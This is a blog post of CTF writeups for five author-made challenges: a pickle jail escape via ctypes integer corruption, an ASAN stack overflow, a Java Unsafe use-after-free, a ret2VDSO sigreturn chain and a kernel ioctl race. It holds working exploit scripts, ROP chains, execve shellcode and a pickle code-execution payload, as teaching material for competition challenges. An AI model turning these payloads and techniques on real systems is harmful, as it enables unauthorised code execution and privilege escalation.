---
layout: post
title: Securinets Finals 2026 | PWN writeups
description: writeups for 1 misc + 4 PWN tasks i authored for Securinets Finals 26 .
tags: ctypes ASAN ret2VDSO Java-Unsafe Kernel Userfaultfd Seq_operations
---

the usual reminder for my yearly reminder 

This is my yearly reminder atp , that i'm looking for a VR , Pentest Or Appsec internship for Q1/Q2 2027 (remote or with relocation) . If you can refer or recommend me for such a position , DM me on discord for further details. you can find my resume at [link](/resume.pdf)
<img src="/assets/posts/house/please.jpg" alt="please" width="100" height=100>

Securinets Quals 2026 was quite a bang , finishing with **96** weight . For the finals , most of the qualified teams managed to make it to Tunisia . And i was tasked to write some PWN tasks (again), i wrote 4 of them .I also had to take into consideration the CTF was 8 hours , so the difficulty and solve time of the challs should be fair to the players . Thats why i had to think of small tricks , without making overly-complex or multi-chain ideas .

Also big shoutout to our sponsor **[SKRED](https://www.skred.app/)** that helped us deliver such a finals !

Enough yapping and lets get to the juice . 

# pySON (misc)

### source
```python
import threading
import ctypes, pwd
import os
import pickle
import base64

os.setgroups([])

os.setgid(pwd.getpwnam("nobody").pw_gid)

def JAIL():
    global INPUT
    libc = ctypes.CDLL(None)
    syscall = libc.syscall
    nobody_uid = pwd.getpwnam("nobody").pw_uid
    SYS_setresuid = 117
    syscall(SYS_setresuid, nobody_uid, nobody_uid, nobody_uid)
    try :
        payload=base64.b64decode(input("juice it  :  ").encode())
        pickle.loads(payload)
    except :
        exit(1)


t = threading.Thread(target=JAIL)
t.start()
t.join()

if 1==2:
    print("nooice !!")
    print(open("flag.txt","r").read())
```

### Code review :

1. code creates a new thread , in the new thread , changes change our UID , EUID and SUID to that of the nobody user .
2. the thread deserializes our data , this a typical deserialization of untrusted data that leads to code execution . 
3. after waiting for the thread to end , the main thread does an impossible ( theoretically at least xd ) check , and if it is right , it prints the flag for us .
```python
if 1==2:
	print("ggs")
	print(open("flag.txt","r").read())
```
### analysis

during the thread execution , this is our id 
```bash
id
uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)
```
so even if we open a shell we can't read the flags because of our underpriviliged user 

which means , instead of trying to look for a way to privescalate from our **nobody** user , it might be easier to actually try to fullfill this condition `1==2` xd 

The trick to the challenge is to mess with python's memory , as the memory of the main thread is shared with our thread , and is also accessible to read/write . We can achieve this with the ctypes library . 

### python internals 

One of the things about python is that everything is an object , even number , even small numbers like  1 , 2 ... . 
we can get the address of the object using the `id(obj)` function 

![img](/assets/posts/finals26/Pasted%20image%2020251218201957.png)

one observation one can make is this 
![img](/assets/posts/finals26/Pasted%20image%2020251218202136.png)

we can see that an int object with value 1 for example always points to same memory region , which is not the case for 257 for example . 
Well with some googling we can find out that this is an optimization python does , as numbers <257 are used more often so it preallocates these objects and always uses them instead of creating/freeing objects . read this [link1](https://docs.python.org/3/c-api/long.html#c.PyLong_FromLong) and [link2](https://arpitbhayani.me/blogs/python-caches-integers/) for extra explanations

So this means , if we have access to memory , we can corrupt the object of **int 1** for example and change its value to 2 !!
lets first try that in gdb and then try that with our deserialization primitive


```bash
>>> id(0x73)
10758416
...
gef> x/10gx 10758416
0xa42910 <_PyRuntime+17680>:    0x00000000ffffffff      0x0000000000a05ec0
0xa42920 <_PyRuntime+17696>:    0x0000000000000008      0x0000000000000073
0xa42930 <_PyRuntime+17712>:    0x00000000ffffffff      0x0000000000a05ec0
0xa42940 <_PyRuntime+17728>:    0x0000000000000008      0x0000000000000074
0xa42950 <_PyRuntime+17744>:    0x00000000ffffffff      0x0000000000a05ec0
### we can see the object real value being at offset 0x18


gef> set *(long*)0xa42928=0x99 # 153

>>> 0x73
153
>>> 0x73==0x99
True
```

with this we can own this comapraison

### exploitation
first we need to trigger arbitrary python code execution from deserialization using the `__reduce__` method .
one payload we can find online is this 
```python
class exp(object):
	def __reduce__(self):
		import os
		return (os.system, ("echo pwned",))
```

with deserialization , we trigger the `breakpoint` function which opens an interactive python debug shell .
So we can execute any python we want easily .
We can use ctypes library for low level memory access . this a code we can use 

```python
INTP = ctypes.POINTER(ctypes.c_int)
ptr = ctypes.cast(id(1)+24, INTP)  ### creates an actual pointer 
ptr[0]=2  # changes the content of the pointer to 2 
```

---


# Bonjour

### code
```c
// clang -fsanitize=address -fsanitize-address-use-after-return=never -g -fno-omit-frame-pointer main.c -no-pie -o main
int main(){

    setup();
    char inp[0x30];
    gets(inp);
    return 1;
}
```
### explanation 

- code was compiled with **ASAN** , which adds a lot of checks and aborts when failing those checks . But we disable checks on return pointer  with `-fsanitize-address-use-after-return=never` to make the challenge solvable quickly , if not for this flag ,  our input would be allocated on some allocated memory rather than the stack , which makes the challenge a whole different one. 
- compiling with ASAN provides our binary with every gadget we need , thus making exploitation easier and sufficient without any particular memory leak . 
- the only thing that changes in our case from a normally compiled binary is the stack frame size => means our offset to RBP changes . FOR this case , stack frame is of size `0xC0` instead of it being `0x30`

```bash
gef> disas main
Dump of assembler code for function main:
   0x00000000004f2870 <+0>:     push   rbp
   0x00000000004f2871 <+1>:     mov    rbp,rsp
   0x00000000004f2874 <+4>:     and    rsp,0xffffffffffffffe0
   0x00000000004f2878 <+8>:     sub    rsp,0xc0
```

- so this challenge actually just comes to finding out the right buffer offset , then it's just a normal execve("/bin/sh") syscall ropchain , you just have to write /bin/sh  in bss before that . 

### exploit

```python
payload=b"a"*0x98

gets=0x000000000041c130
rdi=0x000000000041db8c
rdx=0x0000000000464c02
rsi=0x000000000041d7e0
writable=0x0000000000528000+0xc00
syscall=0x0000000000468649

payload+=p64(rdi)
payload+=p64(writable)
payload+=p64(gets)
payload+=p64(rdi)
payload+=p64(writable)
payload+=p64(rsi)
payload+=p64(0)
payload+=p64(rdx)
payload+=p64(0)
payload+=p64(syscall)
p.sendline(payload)
sleep(1)
p.sendline("/bin/sh\x00")
```

---

# Java Oriented Programming

### Source code review

Movie manager with these functionnalities :
- allocate a Movie (string) with choosen size and save it to a chosen index in the moviePtrs
- edit the name of the movie
- view the contents of the string (memory is not initialized after allocation or reallocation)
- reallocate the Movie (string) to another allocation with chosen size
### Analysis

The program doesnt Allocate using the JVM allocator , it uses the Unsafe package which is used internally by the JVM (at least that's how it is supposed to be xd) .

looking at its [source code](https://github.com/openjdk/jdk21/blob/master/src/java.base/share/classes/jdk/internal/misc/Unsafe.java)

```java

public long allocateMemory(long bytes) {
	bytes = alignToHeapWordSize(bytes);
	allocateMemoryChecks(bytes);
	if (bytes == 0) {
		return 0;
	}
	long p = allocateMemory0(bytes);
	if (p == 0) {
		throw new OutOfMemoryError("Unable to allocate " + bytes + " bytes");
	}
	return p;

}

```

`allocateMemory0` is a native function used by JVM and is implemented in cpp , looking at its [code](https://github.com/openjdk/jdk21/blob/890adb6410dab4606a4f26a942aed02fb2f55387/src/hotspot/share/prims/unsafe.cpp#L348)
```cpp

UNSAFE_ENTRY(jlong, Unsafe_AllocateMemory0(JNIEnv *env, jobject unsafe, jlong size)) {
	size_t sz = (size_t)size;
	assert(is_aligned(sz, HeapWordSize), "sz not aligned");
	void* x = os::malloc(sz, mtOther);
	return addr_to_java(x);

} UNSAFE_END

```

we can see that `Unsafe_AllocateMemory0` allocates memory using the supported system allocator , in our case the `libc malloc` allocator .
same goes for `free` and `realloc` .

This unsafe functionnality is used internally by the JVM to use memory that is not tracked by the `GC` and to have more low-level power in case of optimisations ...

Well this comes with some risks xd

### bugs :

- usage of uninitialized memory after allocation or reallocation , which results in leaking some pointers which is helpful in our case

- the reallocation functionnality is not handled correctly , as it has an edge case . Reading the [manpage](https://linux.die.net/man/3/realloc) , we can see that passing `new size == 0` will free the allocation that we wanted to resize . In this case `U.reallocateMemory` returns 0 then throws an Excpetion , which doesnt revert any of the changes made >>> a dangling pointer of a freed chnuk is left in our collection for use . We now have a Use-After-Free

### exploitation :

- get heap leak from uninitialized chunk memory
- use resize(0) to get a dangling freed pointer 
- use edit on that free chunk for a simple `tcache poisoning` attack
- use the arbitrary allocation to get an allocation into an `rwx` memory region , used by the JVM itself . Interestingly enough ,the rwx region could be calculated from the heap leak . 
- write our own shellcode then at some the jwm will execute it , make sure to pad our shellcode to increase our chances of landing on a correct instruction

```python
add_movie(0,0x3c0)
add_movie(1,0x3c0)

resize_movie(0,0)
resize_movie(1,0)

leak=view_movie(0)[:5]
leak=u64(leak.ljust(8,p8(0)))

ptr0=leak  ### this is ptr0>>12
log.critical(hex(ptr0))

### now we reallocate again but free them in reverse order 

add_movie(3,0x3c0)  ## this is 1 previously
add_movie(4,0x3c0)  ## this is 0 previously

resize_movie(3,0)
resize_movie(4,0)


leak2=view_movie(4)[:6]
leak2=u64(leak2.ljust(8,p8(0))) ### this leak 2 = (ptr0>>12)^ptr1
leak2=(leak2^ptr0) 
log.critical(hex(leak2))

### now we have the exact address of chunk 1, we can defeat safe-linking easily 
### we restore the free list to the way it was "chunk 1 > chunk 2 > null"

add_movie(5,0x3c0)  ## this is 0 previously
add_movie(6,0x3c0)  ## this is 1 previously

resize_movie(0,0)
resize_movie(1,0)


page= leak2&(~0xffffff)
rwx=page-0x102c9000
target=rwx+0xc4a0 -0x300
log.critical("target : "+hex(target))

edit_movie(1,p64(target^(leak2>>12)))
add_movie(11,0x3c0)
add_movie(12,0x3c0)   ### this should hold our allocation
#debug()

shell='''
    lea rdi,[rip+shell]
    mov rsi,0
    mov rdx,0
    mov rax,0x3b
    syscall
    shell:
    .string "/bin/sh"

'''

shellcode=asm(shell)  ### execve("/bin/sh",NULL,NULL) shellcode
edit_movie(12,asm("nop")*0x300+shellcode)
```

---

# ret2Tunisia

the challenge name is ret2Tunisia , but it's close to ret2VDSO challenge , the challenge makes use of the VDSO memory region , which is a kernel specific region (not affected even by docker) . Thats why i provided a qemu setup , to make things more reliable . I also hinted on some debug stuff to help them get started faster.

### source code :

```c
void main(){

    setup();
    char input[0x30];
    printf("most useful leak ever %p\n", &input);

    close(1);

    read(0, input, 0x200);

    return 1;
}
```

### tldr :

- no useful gadgets , stdout is closed so restarting and getting some memory leak is useless . 
- Other than the stack leak , we have absolutely nothing , no PIE leak , no libc or any other stuff .

executing this binary on our machine (outside qemu)
we get this kind of mapping 

```bash
0x00007ffc3c5c8000 0x00007ffc3c5ea000 0x0000000000022000 0x0000000000000000 rw- [stack]  <-  $rbx, $rsp, $rbp, $rsi
0x00007ffc3c5f5000 0x00007ffc3c5f9000 0x0000000000004000 0x0000000000000000 r-- [vvar]
0x00007ffc3c5f9000 0x00007ffc3c5fb000 0x0000000000002000 0x0000000000000000 r-x [vdso]
gef> p 0x00007ffc3c5f5000-0x00007ffc3c5ea000
$1 = 0xb000
```

we can see that there is a region called `VDSO` that has `r-x` which is close to stack (offset between them is maybe 12 bits bruteforceable at worst case) . So yeah lets look up this region from inside the qemu setup . 

![gdb](/assets/posts/finals26/qemu-gdb.png)

So VDSO is at constant offset from stack , not even brute force is needed . 

lets dump that 0x1000 memory region and see what gadgets does it contain . 

```bash
 pwn1 file vdso
vdso: ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, stripped
➜  pwn1 ROPgadget
➜  pwn1 ROPgadget --binary vdso > gadgets                                                                      ➜  pwn1 cat gadgets | grep pop
➜  pwn1 cat gadgets
Gadgets information
...
0x0000733f2cf69554 : mov eax, 0x60 ; syscall
0x0000733f2cf6955c : mov eax, 0xc9 ; syscall
0x0000733f2cf69544 : mov eax, 0xe4 ; syscall
0x0000733f2cf6954c : mov eax, 0xe5 ; syscall
...
0x0000733f2cf69549 : syscall
...
0x0000733f2cf6957e : xor eax, eax ; ret
```


### exploitation
- we have a `syscall` gadget , and a `xor eax, eax` gadget , along side a useless `mov eax, 0x60 ; syscall` gadget
- one easy way to get full control here is to go for a `sigreturn` syscall , but that would require `rax==0xf` which isnt available to us , so we'll have to look for way to do that 

- looking at the registers right when we are returning from main , this is the state of our registers

![gdb](/assets/posts/finals26/registers.png)

looking at the state of those registers , they look very suitable for a `read` syscall , if we could do this , we can feed `0xf` into the read and we'll have `rax==0xf` as a return value , after which we can directly call `syscall` and get a SROP attack . If only we had `$rax==0` 

well thats what the gadget `0x0000733f2cf6957e : xor eax, eax ; ret` is for xd luckily for us 

- after that the SROP payload is just trivial , just make sure to setup the `flags` registers as qemu might crash if they are incorrect 

### solver

```python
p.recvuntil("most useful leak ever ")
leak=int(p.recvline().strip(),16)
log.info("leak: "+hex(leak))
#vdso=leak+0x1740-0x30
vdso=leak+0x450-0x10

log.info("vdso: "+hex(vdso))

xor_rax=vdso+0x57e
syscall=vdso+0x549

ropchain=b"A"*0x30
ropchain+=p64(0)
ropchain+=p64(xor_rax)
ropchain+=p64(syscall) # executes read syscall to control rax , then read 0xf for sigret syscall
ropchain+=p64(syscall) # sigretsyscall

binsh=leak #for now

frame = SigreturnFrame()
frame.rax=0x3b
frame.rdi=binsh
frame.rsi=0
frame.rdx=0
frame.r15=u64("/bin/sh\x00")
frame.rsp=binsh-0x100
frame.csgsfs = 0x002b000000000033
frame.rip=syscall
# $cs: 0x0033 $ss: 0x002b $ds: 0x0000 $es: 0x0000 $fs: 0x0000 $gs: 0x0000

#frame.rip=0x1122334455

ropchain+=bytes(frame)[:0xe8]
p.sendline(ropchain)

pause()
p.sendline(b"/bin/sh\x00".ljust(0xf-1,b"a"))
```

---

# Your favorite benchmark

### tldr 

kernel chall with a race condtion leading to UAF write on `kmem_cache` slabs (chosen size too) , KASLR + SMEP + SMAP disabled . Userfaultd is also accessible from userland without priviliged namespaces . 

### source

```c
static long pwn_ioctl(struct file *file, unsigned int cmd, unsigned long arg)
{
    struct user_req req;
    long ret = 0;

    (void)file;

    if (copy_from_user(&req, (void __user *)arg, sizeof(req)))
        return -1;

    switch (cmd)
    {
    case PWN_IOCTL_ALLOC:
        mutex_lock(&pwn_lock);
        if (obj || req.size == 0 || req.size > PWN_MAX_SIZE)
        {
            ret = -1;
            mutex_unlock(&pwn_lock);
            break;
        }
        obj = kmalloc(req.size, GFP_KERNEL);
        if (!obj)
        {
            ret = -1;
            mutex_unlock(&pwn_lock);
            break;
        }
        obj_size = req.size;
        pr_info("pwn: allocated object size %u\n", req.size);
        mutex_unlock(&pwn_lock);
        break;

    case PWN_IOCTL_FREE:
        mutex_lock(&pwn_lock);
        if (!obj)
        {
            ret = -1;
            mutex_unlock(&pwn_lock);
            break;
        }

        kfree(obj);
        mutex_unlock(&pwn_lock);

        if (put_user(0UL, (unsigned long __user *)req.ret_ptr))
            ret = -1;

        obj = NULL;
        obj_size = 0;
        pr_info("pwn: freed object\n");
        break;

    case PWN_IOCTL_WRITE:
        mutex_lock(&pwn_lock);
        if (!obj || req.size == 0 || req.size > obj_size)
        {
            ret = -1;
            mutex_unlock(&pwn_lock);
            break;
        }
        if (copy_from_user(obj, (void __user *)req.buf, req.size))
            ret = -1;
        pr_info("pwn: wrote %u bytes\n", req.size);
        mutex_unlock(&pwn_lock);
        break;

    default:
        ret = -1;
        break;
    }

    return ret;
}
```

### bug

- in `PWN_IOCTL_FREE` , the lock is released before nulling the pointer , so we can race a `PWN_IOCTL_WRITE` to get a write on that freed pointer before it gets nulled
- although its possible , and the time windows (although being small) is quite decent for exploitation , we can use the `userfaultfd` technique , you can refer to my [article](https://blog.buddurid.tech/ndays/2026-04-10-cve-2020-27786) to get a brief explanation of userfaultd and it's usage
- while the pointer is free and still dangling , we can reallocate it into another object (no need for spraying , only one decisive allocation is enough) that gets allocated from the same size and from the `kmem_cache` slab
- looking up this 'would absolutely recommend' [blogpost](https://ptr-yudai.hatenablog.com/entry/2020/03/16/165628) by ptr yudai , we can choose one easy object like `seq_operations` , which is allocated just by `open("/proc/self/stat")`
- `seq_operations` is a struct of 4 function pointers , the `start` member is executed when you read from that file , so just overwrite the pointer with a `commit_creds(init_task.cred)` , or simply traverse the tasks linked-list until we find our process task , then just overwrite the uid and gid members to 0 (root)   

### exploit

I'll leave it to the reader (or their slopper) to make their own exploit . 

--- 


If you stuck this long , congrats your brain is not fully fried . Hope you learned a thing or 2 from this poorly made writeup . Also feel free to DM me for any question or convo you want . Sayonnara 👋👋 
